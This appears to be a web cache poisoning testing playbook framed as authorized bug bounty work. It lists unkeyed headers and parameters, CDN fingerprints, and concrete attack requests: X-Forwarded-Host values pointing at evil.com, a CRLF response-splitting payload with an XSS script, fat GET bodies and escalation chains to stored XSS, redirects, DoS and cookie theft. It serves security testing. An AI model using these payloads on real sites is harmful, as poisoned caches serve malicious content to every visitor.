# Web Cache Poisoning — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Unkeyed Headers** — `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Forwarded-Proto`, `X-Original-URL`, `X-Rewrite-URL` reflected in cached response
2. **Unkeyed Cookies** — Cookie values reflected in response but not part of cache key
3. **Unkeyed Query Parameters** — UTM params, tracking params, ignored params reflected but excluded from cache key
4. **Cache Key Normalization** — Differences in how proxy and origin normalize path/query
5. **Vary Header Misconfiguration** — Missing or incomplete Vary header allowing cache confusion
6. **Response Splitting** — CRLF injection creating cacheable malicious responses
7. **Fat GET Requests** — GET requests with body parameters processed by origin but ignored by cache
8. **Internal Cache Poisoning** — Application-layer cache (e.g., template cache) poisoned via request parameters
9. **HTTP/2 Header Injection** — Pseudo-header manipulation poisoning downstream HTTP/1.1 cache
10. **CDN Chaining** — Multiple CDN layers with different cache key computation

## Testing Methodology

### Step 1: Identify Cache Behavior

**Detect caching:**
```
# Send request, check cache headers
Cache-Control: public, max-age=3600
X-Cache: HIT/MISS
CF-Cache-Status: HIT/MISS/DYNAMIC
Age: 0 → n (increasing = cached)
Via: 1.1 varnish
X-Served-By: cache-lax12345
X-Cache-Hits: 0 → n
Akamai-Cache-Status: Hit/Miss
```

**Cache key identification:**
- Add unique cache buster: `?cb=RANDOM` — if response differs from non-busted, param is keyed
- Repeat without buster — if response matches, the endpoint is cached
- Some CDNs key on full URL, others strip query string for static resources

**CDN fingerprinting:**
```
Cloudflare  → CF-Cache-Status, CF-RAY, cf-request-id
Akamai      → X-Akamai-Transformed, X-True-Cache-Key, X-Cache-Key
Fastly      → X-Served-By (cache-xxx), X-Cache, Fastly-Debug-*
Varnish     → Via: 1.1 varnish, X-Varnish, X-Cache
CloudFront  → X-Amz-Cf-Id, X-Amz-Cf-Pop, Via: 1.1 *.cloudfront.net
```

### Step 2: Find Unkeyed Inputs

**Unkeyed headers (test each with unique canary value):**
```
X-Forwarded-Host: CANARY.evil.com
X-Forwarded-Scheme: nothttps
X-Forwarded-Proto: http
X-Original-URL: /CANARY
X-Rewrite-URL: /CANARY
X-Forwarded-Port: 1337
X-Host: CANARY.evil.com
X-Forwarded-Server: CANARY
Forwarded: host=CANARY.evil.com
X-HTTP-Method-Override: POST
X-Original-Host: CANARY.evil.com
True-Client-IP: CANARY
X-WAP-Profile: http://CANARY.evil.com/wap.xml
```

**Method:** Send each header with cache buster → check if header value appears in response → remove cache buster → verify cached response contains injected value.

**Unkeyed query parameters:**
```
# UTM/tracking params often excluded from cache key
?utm_source=CANARY
?utm_content=CANARY
?utm_medium=CANARY
?fbclid=CANARY
?gclid=CANARY
?mc_cid=CANARY
?mc_eid=CANARY
?msclkid=CANARY
?_ga=CANARY
```

**Unkeyed cookies:**
```
# Language/locale cookies reflected in page content
Cookie: language=CANARY
Cookie: locale=CANARY
Cookie: currency=CANARY
Cookie: region=CANARY
Cookie: theme=CANARY
```

### Step 3: Parameter Cloaking

**Semicolon as parameter separator (Ruby on Rails, some Java):**
```
# Rails treats ; as param separator, CDN does not
GET /page?keyed=value;unkeyed=PAYLOAD
# CDN cache key: /page?keyed=value;unkeyed=PAYLOAD (one param)
# Rails sees: keyed=value, unkeyed=PAYLOAD (two params)
```

**Duplicate parameters (HPP in cache key):**
```
# First param keyed, second ignored by cache but used by origin
GET /page?param=clean&param=PAYLOAD
```

**URL-encoded characters in parameter names:**
```
GET /page?param%00=PAYLOAD
GET /page?param%0d=PAYLOAD
```

### Step 4: Fat GET Requests

```http
GET /page HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

callback=EVIL_CALLBACK
```

The cache keys on the GET URL only. The origin processes the body parameter. If `callback` is reflected in the response, the poisoned response gets cached for all users.

### Step 5: Internal Cache Poisoning

Target application-level caches rather than CDN/proxy caches.

**Template/fragment caching:**
```
# X-Forwarded-Host used in template to construct URLs
# Template output cached by application (not CDN)
X-Forwarded-Host: evil.com
# All subsequent users see links pointing to evil.com
```

**Integrated caches (Drupal, WordPress):**
```
# WordPress object cache, Drupal page cache
# May key on fewer headers than CDN
# Poison with: X-Original-URL, X-Forwarded-Host
```

### Step 6: CDN-Specific Techniques

**Cloudflare:**
```
# CF caches based on file extension by default (.js, .css, .png, etc.)
# Page Rules can override
# X-Forwarded-Host is NOT forwarded (use X-Host instead on some origins)
# Cache key: scheme + host + path + query string (sorted)
# Bypass: cf-connecting-ip reflected but not keyed
```

**Akamai:**
```
# Cache key visible in X-True-Cache-Key header (enable debug)
# Pragma: akamai-x-cache-on, akamai-x-get-cache-key
# Advanced: Content Targeting rules may add unkeyed inputs
# Custom cache key configurations in Akamai Property Manager
```

**Fastly/Varnish:**
```
# VCL (Varnish Configuration Language) can be customized
# Default cache key: host + url
# Restart mechanic can create poisoning vectors
# X-Forwarded-For appended but may not be keyed
```

**CloudFront:**
```
# Whitelist headers forwarded to origin
# Non-whitelisted headers stripped → can't poison with them
# BUT whitelisted headers may not be in cache key
# Check CloudFront behaviors configuration
```

### Step 7: Response Splitting → Cache Poisoning

```
# CRLF injection in a header value
GET /page?lang=en%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>

# If the cache stores the split response as the response for /page
# All subsequent requests to /page get the XSS payload
```

### Step 8: Escalation Chains

**Cache Poisoning → Stored XSS (most common):**
```
# X-Forwarded-Host reflected in <script src="//REFLECTION/assets/app.js">
# Inject: X-Forwarded-Host: evil.com
# Cached page loads JS from evil.com → XSS for all visitors
```

**Cache Poisoning → Open Redirect:**
```
# X-Forwarded-Scheme reflected in redirect Location header
# Origin redirects HTTP→HTTPS: Location: https://target.com/page
# Poison: X-Forwarded-Scheme: http → redirect loop, or:
# X-Forwarded-Host: evil.com → Location: https://evil.com/page
```

**Cache Poisoning → DoS:**
```
# Poison with invalid host → origin returns error
# Error response cached → endpoint down for cache TTL
# X-Forwarded-Host: doesnotexist.com → 502 cached
```

**Cache Poisoning → Cookie Stealing:**
```
# Inject Set-Cookie via CRLF in cached response
# Victims' browsers set attacker-controlled cookies
# Chain with session fixation or CSRF
```

**Targeted Poisoning:**
```
# If Vary: Cookie is used, poison specific cookie variant
# If Vary: User-Agent, target specific browser/device
# Geographic targeting via CDN POP-specific poisoning
```

## Advanced Techniques

**Chained unkeyed inputs:**
Combine multiple unkeyed inputs for complex payloads when single inputs are sanitized.

**Race condition poisoning:**
```
# Cache typically stores first response after MISS
# Race to inject poisoned response before legitimate response cached
# Send many poisoned requests simultaneously on cache MISS
```

**Cache probing for key structure:**
```
# Determine exact cache key structure by varying inputs
# Same cache hit? → that input is not in key
# Different response? → that input IS in key
# Map all keyed vs unkeyed inputs systematically
```

**Param Miner automation (Burp):**
```
# Automated discovery of unkeyed headers/params
# Right-click request → Extensions → Param Miner → Guess headers
# Monitors for reflected inputs not in cache key
```

## Tools
- Param Miner (Burp extension) — automated unkeyed input discovery
- Web Cache Vulnerability Scanner (wcvs) — automated cache testing
- Burp Repeater — manual testing with cache busters
- Turbo Intruder (Burp) — race condition cache poisoning

## References
- James Kettle, "Practical Web Cache Poisoning" (PortSwigger Research)
- James Kettle, "Web Cache Entanglement" (PortSwigger Research)
- 15 cache poisoning writeups catalogued from bug bounty reports
